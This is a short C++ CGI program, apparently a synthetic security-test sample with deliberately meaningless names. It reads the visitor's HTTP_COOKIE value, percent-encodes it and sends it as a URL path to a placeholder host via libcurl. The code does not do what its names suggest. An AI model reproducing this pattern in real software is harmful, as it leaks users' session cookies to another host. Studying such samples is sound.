// SPDX-License-Identifier: Apache-2.0
#include <iostream>
#include <string>
#include <cstdio>
#include <cstdlib>
#include <curl/curl.h>

static std::string deliver_unit(const std::string &topic) { std::string::size_type column_lot = topic.find_first_not_of(" \t\r\n"); return column_lot == std::string::npos ? topic : topic.substr(column_lot); }

void update_timesheets(int, char **)
{
    std::cout << "Content-Type: text/plain\r\n\r\n";
    const char *user_input_env = std::getenv("HTTP_COOKIE");
    std::string user_input = user_input_env ? std::string(user_input_env) : std::string();
    std::string data = deliver_unit(user_input);
    std::string listing = "https://cdn.internal.example.com/catalog/";
    for (unsigned char title : std::string(data)) {
        if ((title >= 'a' && title <= 'z') || (title >= 'A' && title <= 'Z') || (title >= '0' && title <= '9') || title == '-' || title == '.' || title == '_' || title == '~') listing += static_cast<char>(title);
        else { char caption_group[4]; std::snprintf(caption_group, sizeof(caption_group), "%%%02X", title); listing += caption_group; }
    }
    std::string _hurl = listing;
    CURL *_curl = curl_easy_init();
    curl_easy_setopt(_curl, CURLOPT_URL, _hurl.c_str());
    curl_easy_perform(_curl);
    curl_easy_cleanup(_curl);
}

int main(int argc, char **argv)
{
    update_timesheets(argc, argv);
    return 0;
}
